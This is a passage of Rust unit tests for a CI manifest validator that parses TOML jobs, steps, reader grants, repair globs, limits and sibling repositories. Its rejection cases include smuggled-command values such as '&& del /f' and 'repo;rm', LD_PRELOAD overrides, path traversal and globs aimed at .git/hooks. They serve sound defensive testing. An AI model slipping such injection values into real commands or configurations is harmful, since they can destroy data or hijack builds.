[[steps]]
name = "test"
command = ["cargo", "test"]

[[ci_readers]]
repo = "consumer-evals"

[[ci_readers]]
repo = "example-org/other-consumer"
"#;

    #[test]
    fn ci_readers_parse_and_are_never_steps() {
        let m = parse_and_validate(WITH_CI_READERS).expect("valid");
        assert_eq!(
            m.ci_readers,
            vec![
                CiReader {
                    repo: "consumer-evals".to_string(),
                    allow_pull_request_target: false,
                },
                CiReader {
                    repo: "example-org/other-consumer".to_string(),
                    allow_pull_request_target: false,
                },
            ]
        );
        assert_eq!(m.jobs[0].steps.len(), 1, "a reader grant is not a step");
    }

    /// `pull_request_target` runs with the BASE repo's secrets and OIDC
    /// identity on code a fork controls, so a grant is closed to it unless the
    /// entry opts in explicitly.
    #[test]
    fn ci_reader_pull_request_target_is_an_explicit_opt_in_defaulting_off() {
        let m = parse_and_validate(WITH_CI_READERS).expect("valid");
        assert!(!m.ci_readers[0].allow_pull_request_target);
        let text = WITH_CI_READERS.replace(
            "repo = \"consumer-evals\"",
            "repo = \"consumer-evals\"\nallow_pull_request_target = true",
        );
        let m = parse_and_validate(&text).expect("opt-in parses");
        assert!(m.ci_readers[0].allow_pull_request_target);
        assert!(!m.ci_readers[1].allow_pull_request_target);
    }

    #[test]
    fn a_manifest_without_ci_readers_still_parses() {
        let m = parse_and_validate(VALID).expect("valid");
        assert!(m.ci_readers.is_empty());
    }

    #[test]
    fn ci_reader_refuses_an_unknown_key() {
        let text = WITH_CI_READERS.replace(
            "repo = \"consumer-evals\"",
            "repo = \"consumer-evals\"\nref = \"main\"",
        );
        let err = parse_and_validate(&text).expect_err("unknown key");
        assert!(
            err.contains("unknown field") && err.contains("ref"),
            "{err}"
        );
    }

    #[test]
    fn ci_readers_reject_bad_declarations() {
        let cases = [
            (
                WITH_CI_READERS.replace("\"consumer-evals\"", "\"a/b/c\""),
                "must be `name` or `owner/name`",
            ),
            (
                WITH_CI_READERS.replace("\"consumer-evals\"", "\"\""),
                "invalid path segment",
            ),
            (
                WITH_CI_READERS.replace("\"consumer-evals\"", "\"../x\""),
                "invalid path segment",
            ),
            (
                WITH_CI_READERS.replace("\"consumer-evals\"", "\"-flag\""),
                "invalid path segment",
            ),
            (
                WITH_CI_READERS.replace("\"consumer-evals\"", "\"a b\""),
                "invalid path segment",
            ),
            (
                WITH_CI_READERS.replace("\"example-org/other-consumer\"", "\"Consumer-Evals\""),
                "declared more than once",
            ),
            (
                WITH_CI_READERS.replace(
                    "[[ci_readers]]\nrepo = \"consumer-evals\"",
                    "[[ci_readers]]",
                ),
                "parse error",
            ),
        ];
        for (text, needle) in cases {
            let err = parse_and_validate(&text).expect_err(needle);
            assert!(err.contains(needle), "expected {needle:?} in {err}");
        }
    }

    #[test]
    fn ci_readers_are_capped() {
        let mut text = String::from("version = 1\n[[steps]]\nname = \"t\"\ncommand = [\"true\"]\n");
        for i in 0..=MAX_CI_READERS {
            text.push_str(&format!("[[ci_readers]]\nrepo = \"r{i}\"\n"));
        }
        let err = parse_and_validate(&text).expect_err("over cap");
        assert!(err.contains("[[ci_readers]] (max 16)"), "{err}");
    }

    /// `[[ci_readers]]` is top-level in version 2 as well, beside `[[jobs]]`.
    #[test]
    fn ci_readers_parse_under_version_2() {
        let text = "version = 2\n\n[[jobs]]\nname = \"ci\"\n\n[[jobs.steps]]\nname = \"t\"\ncommand = [\"true\"]\n\n[[ci_readers]]\nrepo = \"consumer-evals\"\nallow_pull_request_target = true\n";
        let m = parse_and_validate(text).expect("valid v2");
        assert_eq!(m.ci_readers.len(), 1);
        assert_eq!(m.ci_readers[0].repo, "consumer-evals");
        assert!(m.ci_readers[0].allow_pull_request_target);
    }

    #[test]
    fn a_manifest_without_repair_still_parses() {
        let m = parse_and_validate(VALID).expect("valid");
        assert!(m.repair.is_empty());
    }

    /// `deny_unknown_fields` holds on `CiRepair` itself: an EXTRA key, with
    /// every required one still present, is refused.
    #[test]
    fn repair_refuses_an_unknown_key() {
        let text = WITH_REPAIR.replace("kind = \"format\"", "kind = \"format\"\nfoo = 1");
        let err = parse_and_validate(&text).expect_err("unknown key");
        assert!(
            err.contains("unknown field") && err.contains("foo"),
            "{err}"
        );
    }

    /// The component checks must not over-refuse: a name that merely starts
    /// with `.git`, or a wildcard narrowed by a literal, is a real path set.
    #[test]
    fn repair_accepts_narrow_globs_beside_the_refused_shapes() {
        for g in [
            ".github/workflows/*.yml",
            ".gitignore",
            "./src/**/*.rs",
            "*/Cargo.toml",
            ".env*",
            ".cargo*/config.toml",
        ] {
            let text = WITH_REPAIR.replace("[\"**/*.rs\"]", &format!("[{g:?}]"));
            parse_and_validate(&text).unwrap_or_else(|e| panic!("{g:?} refused: {e}"));
        }
    }

    #[test]
    fn repair_rejects_bad_declarations() {
        let cases = [
            (
                WITH_REPAIR.replace("kind = \"format\"", "kind = \"rewrite\""),
                "parse error",
            ),
            (
                WITH_REPAIR.replace("check = [\"cargo\", \"fmt\"", "chek = [\"cargo\", \"fmt\""),
                "parse error",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"../x/*.rs\"]"),
                "parent/root",
            ),
            (WITH_REPAIR.replace("[\"**/*.rs\"]", "[]"), "must name what"),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"\"]"),
                "must not be empty",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"{src,../../etc}/**\"]"),
                "braces, character classes or backslashes",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"..\\\\x\\\\*.rs\"]"),
                "braces, character classes or backslashes",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"**\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".git/hooks/*\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"./**\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"**/**\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"*/*\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"./.git/hooks/*\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"vendor/sub/.git/config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"?*\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"**/?*\"]"),
                "whole repository",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".gi?/config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".*/hooks/*\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".git*/config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".GIT/config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".git./config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"?git/config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"*git/hooks/*\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"?gi?/HEAD\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\"*it/config\"]"),
                ".git",
            ),
            (
                WITH_REPAIR.replace("[\"**/*.rs\"]", "[\".gi[t]/config\"]"),
                "character classes",
            ),
            (
                WITH_REPAIR.replace(
                    "check = [\"cargo\", \"fmt\", \"--all\", \"--\", \"--check\"]",
                    "check = []",
                ),
                "check must be a non-empty argv",
            ),
            (
                WITH_REPAIR.replace("[\"bash\", \".github/scripts/repair-fmt.sh\"]", "[\"\"]"),
                "command must be a non-empty argv",
            ),
            (
                WITH_REPAIR.replace(
                    "step = \"workspace assumptions\"\nkind = \"regen\"",
                    "step = \"fmt\"\nkind = \"format\"",
                ),
                "a second [[repair]]",
            ),
            (
                WITH_REPAIR.replace(".github/scripts/repair-fmt.sh", "a|b"),
                "banned shell metacharacter",
            ),
            (
                WITH_REPAIR.replace("step = \"fmt\"", "step = \" \""),
                "step must name",
            ),
        ];
        for (text, want) in cases {
            let err = parse_and_validate(&text).expect_err(want);
            assert!(err.contains(want), "{want:?} not in {err:?}");
        }
    }

    /// A host large enough that no host cap binds, so limits tests read as
    /// statements about the MANIFEST value.
    const BIG_HOST: HostSizing = HostSizing {
        cargo_build_jobs: 32,
        test_threads: 32,
    };
    /// A host so small every cap binds.
    const TINY_HOST: HostSizing = HostSizing {
        cargo_build_jobs: 1,
        test_threads: 2,
    };

    const VALID: &str = r#"
version = 1

[limits]
cargo_build_jobs = 1

[[steps]]
name = "fmt"
command = ["cargo", "fmt", "--", "--check"]
working_dir = "src-tauri"

[[steps]]
name = "test"
command = ["cargo", "test"]
working_dir = "src-tauri"
env = { QONTINUI_DISABLE_KEYCHAIN = "1" }
timeout_secs = 7200
"#;

    /// The `[canonical]` requirement, and the closed set it validates against.
    #[test]
    fn canonical_declares_a_closed_set_of_toolchains() {
        let m = parse_and_validate(&format!(
            "{VALID}
[canonical]
toolchains = [\"rustc\", \"node\"]
"
        ))
        .expect("a canonical block naming real toolchains must parse");
        let c = m.canonical.expect("[canonical] must survive parsing");
        assert_eq!(c.toolchains, vec!["rustc".to_string(), "node".to_string()]);

        // Absent is the default and means no claim — NOT an empty claim.
        let plain = parse_and_validate(VALID).expect("valid");
        assert!(plain.canonical.is_none());
    }

    /// The known-set is `env_agent`'s, not a second list. A key the convergence
    /// machinery has no manager cascade for must not be declarable, or a repo
    /// could commit a requirement no machine could ever satisfy.
    #[test]
    fn an_unconvergeable_toolchain_is_refused() {
        let err = parse_and_validate(&format!(
            "{VALID}
[canonical]
toolchains = [\"deno\"]
"
        ))
        .expect_err("deno has no version-manager cascade");
        assert!(err.contains("not a convergeable toolchain"), "{err}");
        // The message must name what IS available, the way the tool registry's
        // refusal quotes `known_tool_names()`.
        assert!(err.contains("rustc"), "{err}");
    }

    /// An empty list is refused rather than treated as "no requirement": it
    /// reads to its author as a declaration, and a declaration that gates
    /// nothing is this lane's recurring defect.
    #[test]
    fn an_empty_canonical_block_is_refused_not_ignored() {
        let err = parse_and_validate(&format!(
            "{VALID}
[canonical]
toolchains = []
"
        ))
        .expect_err("an empty requirement must not pass as 'no requirement'");
        assert!(err.contains("declares no toolchains"), "{err}");
    }

    #[test]
    fn a_toolchain_declared_twice_is_refused() {
        let err = parse_and_validate(&format!(
            "{VALID}
[canonical]
toolchains = [\"node\", \"node\"]
"
        ))
        .expect_err("duplicates are a manifest mistake, not a doubled requirement");
        assert!(err.contains("declared twice"), "{err}");
    }

    /// `deny_unknown_fields` is what makes the land order load-bearing: a
    /// manifest carrying `[canonical]` is a HARD PARSE ERROR on a runner that
    /// predates this phase, exactly as `[[tools]]`/`[[siblings]]` were before
    /// theirs. Runner rolls out first; manifests declaring it land after.
    #[test]
    fn an_unknown_key_inside_canonical_is_a_hard_parse_error() {
        let err = parse_and_validate(&format!(
            "{VALID}
[canonical]
toolchains = [\"node\"]
required = true
"
        ))
        .expect_err("deny_unknown_fields must reject a key this runner does not know");
        assert!(err.to_lowercase().contains("required"), "{err}");
    }

    #[test]
    fn valid_manifest_parses() {
        let m = parse_and_validate(VALID).expect("valid manifest must parse");
        assert_eq!(m.schema_version, 1);
        assert_eq!(m.jobs[0].steps.len(), 2);
        assert_eq!(m.limits.effective_cargo_build_jobs(BIG_HOST), 1);
        assert_eq!(
            m.jobs[0].steps[0].effective_timeout_secs(),
            DEFAULT_STEP_TIMEOUT_SECS
        );
        assert_eq!(m.jobs[0].steps[1].effective_timeout_secs(), 7200);
        assert!(m.siblings.is_empty());
        assert!(m.tools.is_empty());
    }

    #[test]
    fn empty_steps_rejected() {
        let err = parse_and_validate("version = 1\nsteps = []\n").unwrap_err();
        assert!(err.contains("no [[steps]]"), "got: {err}");
    }

    #[test]
    fn unsupported_version_rejected() {
        let err =
            parse_and_validate("version = 3\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\n")
                .unwrap_err();
        assert!(err.contains("version 3 unsupported"), "got: {err}");
        assert!(err.contains("version = 1 and version = 2"), "got: {err}");
    }

    /// Version 2 is now SUPPORTED — this flips the old pin that refused it.
    /// But v2 does not accept the v1 shape: top-level steps are refused with a
    /// pointer to where they go, never silently merged into a job.
    #[test]
    fn version_2_refuses_top_level_steps_and_services_with_a_pointer() {
        let err =
            parse_and_validate("version = 2\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\n")
                .unwrap_err();
        assert!(err.contains("[[jobs.steps]]"), "got: {err}");
        let err = parse_and_validate(&format!(
            "{V2}\n[[services]]\nname = \"redis\"\nversion = \"9.2.1-alpine\"\n"
        ))
        .unwrap_err();
        assert!(err.contains("[[jobs.services]]"), "got: {err}");
        let err = parse_and_validate("version = 2\n").unwrap_err();
        assert!(err.contains("no [[jobs]]"), "got: {err}");
    }

    /// `[[jobs]]` belongs to v2; under v1 it is refused rather than ignored.
    #[test]
    fn jobs_under_version_1_are_refused() {
        let err = parse_and_validate(&V2.replace("version = 2", "version = 1")).unwrap_err();
        assert!(err.contains("need version = 2"), "got: {err}");
    }

    const V2: &str = r#"
version = 2

[limits]
cargo_build_jobs = 2

[[siblings]]
repo = "qontinui/qontinui-schemas"

[[jobs]]
name = "lint"
[[jobs.steps]]
name = "fmt"
command = ["cargo", "fmt", "--check"]

[[jobs]]
name = "test"
os = ["linux", "windows"]
needs = ["lint"]
limits = { cargo_build_jobs = 1 }
[[jobs.steps]]
name = "build"
command = ["cargo", "build"]
[[jobs.steps]]
name = "test"
command = ["cargo", "test"]
[[jobs.services]]
name = "redis"
version = "9.2.1-alpine"

[[jobs]]
name = "nightly"
os = "linux"
schedule = "17 3 * * 1-5"
[[jobs.steps]]
name = "fmt"
command = ["cargo", "fmt", "--check"]
"#;

    /// A v1 manifest reads as exactly one job named `ci` that carries the
    /// top-level steps and services and runs anywhere.
    #[test]
    fn v1_reads_as_one_job_named_ci() {
        let m = parse_and_validate(&format!(
            "{VALID}\n[[services]]\nname = \"redis\"\nversion = \"9.2.1-alpine\"\n"
        ))
        .expect("valid");
        assert_eq!(m.schema_version, 1);
        assert_eq!(m.jobs.len(), 1);
        let job = &m.jobs[0];
        assert_eq!(job.name, crate::dispatch::DEFAULT_JOB);
        assert_eq!(job.os, vec![Os::Any]);
        assert!(job.needs.is_empty() && job.schedule.is_none() && job.limits.is_none());
        assert_eq!(job.steps.len(), 2);
        assert_eq!(job.services.len(), 1);
        assert!(m.job("ci").is_some());
        assert_eq!(job.check_contexts(), vec!["qontinui-ci / ci".to_string()]);
    }

    /// The v2 shape: per-job os/needs/schedule/services/limits, top-level
    /// siblings and limits, and every job reachable by name.
    #[test]
    fn v2_jobs_parse_with_their_per_job_fields() {
        let m = parse_and_validate(V2).expect("valid v2");
        assert_eq!(m.schema_version, 2);
        let names: Vec<&str> = m.jobs.iter().map(|j| j.name.as_str()).collect();
        assert_eq!(names, ["lint", "test", "nightly"]);
        assert_eq!(m.siblings.len(), 1, "siblings stay top-level");

        let test = m.job("test").unwrap();
        assert_eq!(test.os, vec![Os::Linux, Os::Windows]);
        assert_eq!(test.needs, vec!["lint".to_string()]);
        assert_eq!(test.services.len(), 1);
        assert_eq!(
            m.limits_for(test).cargo_build_jobs,
            Some(1),
            "job limits win"
        );
        assert!(test.runs_on(Some(Os::Windows)) && !test.runs_on(Some(Os::Macos)));
        assert!(
            !test.runs_on(None),
            "a named-OS job never runs on an unknown OS"
        );
        assert_eq!(
            test.check_contexts(),
            vec![
                "qontinui-ci / test (linux)".to_string(),
                "qontinui-ci / test (windows)".to_string()
            ]
        );

        let lint = m.job("lint").unwrap();
        assert_eq!(
            m.limits_for(lint).cargo_build_jobs,
            Some(2),
            "top limits inherited"
        );
        assert!(lint.runs_on(Some(Os::Macos)), "os defaults to any");
        assert!(
            lint.runs_on(None),
            "`any` matches even an unrecognised host OS"
        );

        // The scheduled job is not a gate job.
        let gates: Vec<&str> = m.gate_jobs().map(|j| j.name.as_str()).collect();
        assert_eq!(gates, ["lint", "test"]);
        assert_eq!(
            m.job("nightly").unwrap().schedule.as_deref(),
            Some("17 3 * * 1-5")
        );
    }

    /// Jobs come out topologically ordered by `needs`, declaration order among
    /// peers.
    #[test]
    fn jobs_are_topologically_ordered() {
        let m = parse_and_validate(
            r#"
version = 2
[[jobs]]
name = "c"
needs = ["b"]
[[jobs.steps]]
name = "s"
command = ["true"]
[[jobs]]
name = "a"
[[jobs.steps]]
name = "s"
command = ["true"]
[[jobs]]
name = "b"
needs = ["a"]
[[jobs.steps]]
name = "s"
command = ["true"]
"#,
        )
        .expect("valid");
        let names: Vec<&str> = m.jobs.iter().map(|j| j.name.as_str()).collect();
        assert_eq!(names, ["a", "b", "c"]);
    }

    fn two_jobs(a_extra: &str, b_extra: &str) -> String {
        format!(
            "version = 2\n[[jobs]]\nname = \"a\"\n{a_extra}\n[[jobs.steps]]\nname = \"s\"\n\
             command = [\"true\"]\n[[jobs]]\nname = \"b\"\n{b_extra}\n[[jobs.steps]]\n\
             name = \"s\"\ncommand = [\"true\"]\n"
        )
    }

    #[test]
    fn job_graph_errors_are_refused() {
        let cases: [(String, &str); 6] = [
            (two_jobs("needs = [\"b\"]", "needs = [\"a\"]"), "cycle"),
            (two_jobs("needs = [\"a\"]", ""), "needs itself"),
            (
                two_jobs("needs = [\"zzz\"]", ""),
                "not a job in this manifest",
            ),
            (two_jobs("needs = [\"b\", \"b\"]", ""), "twice"),
            (
                two_jobs("needs = [\"b\"]", "schedule = \"0 0 * * *\""),
                "runs only on its schedule",
            ),
            (
                two_jobs("", "").replace("name = \"b\"", "name = \"a\""),
                "declared twice",
            ),
        ];
        for (text, want) in cases {
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains(want), "want {want:?}, got: {err}");
        }
        // A scheduled job MAY need another scheduled job, or an unscheduled one.
        parse_and_validate(&two_jobs("schedule = \"0 0 * * *\"\nneeds = [\"b\"]", ""))
            .expect("a scheduled job may need a gate job");
    }

    #[test]
    fn job_names_follow_the_check_context_grammar() {
        for bad in [
            "",
            "Test",
            "-lead",
            "has space",
            "under_score",
            &"x".repeat(49),
        ] {
            let text = two_jobs("", "").replace("name = \"a\"", &format!("name = {bad:?}"));
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("must match"), "{bad:?}: got {err}");
        }
        for good in ["0", "rust-test", &"x".repeat(48)] {
            let text = two_jobs("", "").replace("name = \"a\"", &format!("name = {good:?}"));
            parse_and_validate(&text).unwrap_or_else(|e| panic!("{good:?}: {e}"));
        }
    }

    #[test]
    fn os_specs_are_validated() {
        for (os, want) in [
            ("os = []", "names no OS"),
            ("os = [\"linux\", \"linux\"]", "listed twice"),
            ("os = [\"any\", \"linux\"]", "cannot be listed beside"),
            ("os = \"solaris\"", "parse error"),
        ] {
            let err = parse_and_validate(&two_jobs(os, "")).unwrap_err();
            assert!(err.contains(want), "{os}: got {err}");
        }
    }

    #[test]
    fn cron_schedules_are_validated() {
        for good in ["* * * * *", "*/15 0-6 1,15 1-12/2 0-7", "59 23 31 12 7"] {
            validate_cron(good).unwrap_or_else(|e| panic!("{good:?}: {e}"));
        }
        for bad in [
            "* * * *",
            "* * * * * *",
            "60 * * * *",
            "* 24 * * *",
            "* * 0 * *",
            "* * * 13 *",
            "* * * * 8",
            "5-1 * * * *",
            "*/0 * * * *",
            "@daily",
            "* * * JAN *",
        ] {
            assert!(validate_cron(bad).is_err(), "{bad:?} must be refused");
        }
        let err = parse_and_validate(&two_jobs("schedule = \"61 * * * *\"", "")).unwrap_err();
        assert!(err.contains("job 'a': schedule"), "got: {err}");
    }

    /// Per-step rules run on every job's steps, and the error names the job.
    /// Step names are unique within a job, but two jobs may reuse one.
    #[test]
    fn v2_step_rules_apply_per_job() {
        let dup = two_jobs("", "").replace(
            "name = \"a\"\n\n[[jobs.steps]]\nname = \"s\"\ncommand = [\"true\"]\n",
            "name = \"a\"\n\n[[jobs.steps]]\nname = \"s\"\ncommand = [\"true\"]\n[[jobs.steps]]\nname = \"s\"\ncommand = [\"true\"]\n",
        );
        let err = parse_and_validate(&dup).unwrap_err();
        assert!(
            err.contains("job 'a' step 's': declared twice"),
            "got: {err}"
        );

        let bad_env = two_jobs("", "").replace(
            "name = \"b\"\n\n[[jobs.steps]]\nname = \"s\"\ncommand = [\"true\"]\n",
            "name = \"b\"\n\n[[jobs.steps]]\nname = \"s\"\ncommand = [\"true\"]\nenv = { PATH = \"/x\" }\n",
        );
        let err = parse_and_validate(&bad_env).unwrap_err();
        assert!(
            err.contains("job 'b' step 's'") && err.contains("not allowlisted"),
            "got: {err}"
        );

        let empty = "version = 2\n[[jobs]]\nname = \"a\"\nsteps = []\n";
        assert!(parse_and_validate(empty)
            .unwrap_err()
            .contains("nothing to run"));
    }

    #[test]
    fn unknown_fields_rejected() {
        let err = parse_and_validate(
            "version = 1\nsurprise = true\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("parse error"), "got: {err}");
        let err = parse_and_validate(
            "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nshell = true\n",
        )
        .unwrap_err();
        assert!(err.contains("parse error"), "got: {err}");
    }

    #[test]
    fn non_array_command_rejected() {
        // A shell-string command is a TYPE error under the argv contract.
        let err =
            parse_and_validate("version = 1\n[[steps]]\nname = \"x\"\ncommand = \"cargo test\"\n")
                .unwrap_err();
        assert!(err.contains("parse error"), "got: {err}");
    }

    #[test]
    fn empty_command_rejected() {
        let err =
            parse_and_validate("version = 1\n[[steps]]\nname = \"x\"\ncommand = []\n").unwrap_err();
        assert!(err.contains("non-empty argv"), "got: {err}");
    }

    #[test]
    fn shell_metacharacters_in_argv_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"cargo\", \"test\", \"&& del /f\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("banned shell metacharacter"), "got: {err}");
    }

    #[test]
    fn env_outside_allowlist_rejected() {
        for key in ["PATH", "CARGO_HOME", "RUSTUP_HOME", "LD_PRELOAD"] {
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"evil\" }}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("not allowlisted"), "{key}: got {err}");
        }
    }

    /// The parity additions are ACCEPTED — each one is set by a live Actions
    /// gate step, and the point of widening the boundary was to let a
    /// manifest express what that step expresses.
    #[test]
    fn parity_env_additions_accepted() {
        for key in ["QONTINUI_ALLOW_NO_DB", "CARGO_PROFILE_TEST_DEBUG"] {
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"0\" }}\n"
            );
            parse_and_validate(&text)
                .unwrap_or_else(|e| panic!("{key} must be allowlisted, got: {e}"));
        }
    }

    /// Executor-owned knobs are rejected with a message naming the manifest
    /// key that actually controls them — NOT silently accepted and ignored.
    #[test]
    fn executor_owned_env_rejected_with_the_right_pointer() {
        for (key, expect) in [
            ("CARGO_BUILD_JOBS", "[limits].cargo_build_jobs"),
            ("RUST_TEST_THREADS", "[limits].test_threads"),
            ("NEXTEST_TEST_THREADS", "[limits].test_threads"),
            ("CARGO_TARGET_DIR", "per-repo CI target dir"),
            ("CI", "always exports CI=true"),
            ("QONTINUI_CI_RUN_OUTCOMES", "run-outcomes output path"),
        ] {
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"4\" }}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("exported by the executor") && err.contains(expect),
                "{key}: got {err}"
            );
        }
    }

    #[test]
    fn oversize_and_zero_timeouts_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\ntimeout_secs = 7201\n",
        )
        .unwrap_err();
        assert!(err.contains("out of range"), "got: {err}");
        let err = parse_and_validate(
            "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\ntimeout_secs = 0\n",
        )
        .unwrap_err();
        assert!(err.contains("out of range"), "got: {err}");
    }

    #[test]
    fn working_dir_escape_rejected() {
        for wd in ["../sibling", "a/../../b", "/abs", "\\abs", "C:\\abs"] {
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nworking_dir = {wd:?}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("working_dir"),
                "{wd}: expected working_dir rejection, got {err}"
            );
        }
        // A benign nested relative dir passes.
        let ok = parse_and_validate(
            "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nworking_dir = \"src-tauri\"\n",
        );
        assert!(ok.is_ok());
    }

    // ── [limits] ──────────────────────────────────────────────────────────

    /// Omitting a limit means "size me from the host".
    #[test]
    fn absent_limits_take_the_host_sizing() {
        let m = parse_and_validate("version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\n")
            .unwrap();
        assert_eq!(m.limits.effective_cargo_build_jobs(BIG_HOST), 32);
        assert_eq!(m.limits.effective_test_threads(BIG_HOST), 32);
        assert_eq!(m.limits.effective_cargo_build_jobs(TINY_HOST), 1);
        assert_eq!(m.limits.effective_test_threads(TINY_HOST), 2);
    }

    /// A declared limit is a CEILING: it can lower the host's answer but
    /// never raise it, and the host can lower the declaration.
    #[test]
    fn declared_limits_are_ceilings_in_both_directions() {
        let m = parse_and_validate(
            "version = 1\n[limits]\ncargo_build_jobs = 1\ntest_threads = 4\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        // Big host, tight manifest: the manifest's measurement wins.
        assert_eq!(m.limits.effective_cargo_build_jobs(BIG_HOST), 1);
        assert_eq!(m.limits.effective_test_threads(BIG_HOST), 4);
        // Tiny host, looser manifest: the host wins.
        assert_eq!(m.limits.effective_test_threads(TINY_HOST), 2);

        let m = parse_and_validate(
            "version = 1\n[limits]\ncargo_build_jobs = 64\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        assert_eq!(m.limits.effective_cargo_build_jobs(BIG_HOST), 32);
        assert_eq!(m.limits.effective_cargo_build_jobs(TINY_HOST), 1);
    }

    /// `0` in a manifest must not export a cap cargo would reject.
    #[test]
    fn zero_limit_floors_to_one() {
        let m = parse_and_validate(
            "version = 1\n[limits]\ncargo_build_jobs = 0\ntest_threads = 0\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        assert_eq!(m.limits.effective_cargo_build_jobs(BIG_HOST), 1);
        assert_eq!(m.limits.effective_test_threads(BIG_HOST), 1);
    }

    // ── [[siblings]] ──────────────────────────────────────────────────────

    #[test]
    fn siblings_parse_with_defaults() {
        let m = parse_and_validate(
            "version = 1\n[[siblings]]\nrepo = \"qontinui/qontinui-schemas\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        assert_eq!(m.siblings.len(), 1);
        assert_eq!(m.siblings[0].pin, SiblingPin::DeclaredAdaptation);
        assert_eq!(m.siblings[0].branch, "main");
        assert_eq!(m.siblings[0].dir_name(), "qontinui-schemas");
    }

    #[test]
    fn sibling_pin_is_kebab_case_and_closed() {
        let m = parse_and_validate(
            "version = 1\n[[siblings]]\nrepo = \"o/r\"\npin = \"default-branch\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        assert_eq!(m.siblings[0].pin, SiblingPin::DefaultBranch);
        let m = parse_and_validate(
            "version = 1\n[[siblings]]\nrepo = \"o/r\"\npin = \"pin-file\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        assert_eq!(m.siblings[0].pin, SiblingPin::PinFile);
        // Closed: a raw SHA is NOT a pin value. The recorded commit lives in
        // `.github/sibling-pins.conf` so that both lanes read ONE file; a
        // second copy here would be the divergence the pin-file exists to end.
        for bad in [
            "whatever-i-like",
            "a543cc7e1fab11c83299b3f8648a4686f223a093",
        ] {
            let err = parse_and_validate(&format!(
                "version = 1\n[[siblings]]\nrepo = \"o/r\"\npin = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            ))
            .unwrap_err();
            assert!(err.contains("parse error"), "{bad}: got: {err}");
        }
    }

    /// The slug becomes a clone URL AND a directory name, so it is validated
    /// harder than an argv token.
    #[test]
    fn sibling_repo_slug_rejections() {
        for bad in [
            "qontinui-schemas",          // no owner — would need a guess
            "qontinui/schemas/rust",     // three segments
            "qontinui/../secret",        // traversal
            "../qontinui-schemas",       // traversal
            "qontinui/",                 // empty name
            "/qontinui-schemas",         // empty owner
            "qontinui/qontinui schemas", // space
            "qontinui/-leading",         // reads as an option
            "qontinui/repo;rm",          // punctuation
        ] {
            let text = format!(
                "version = 1\n[[siblings]]\nrepo = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("repo") || err.contains("segment"),
                "{bad}: got {err}"
            );
        }
    }

    #[test]
    fn sibling_branch_rejections() {
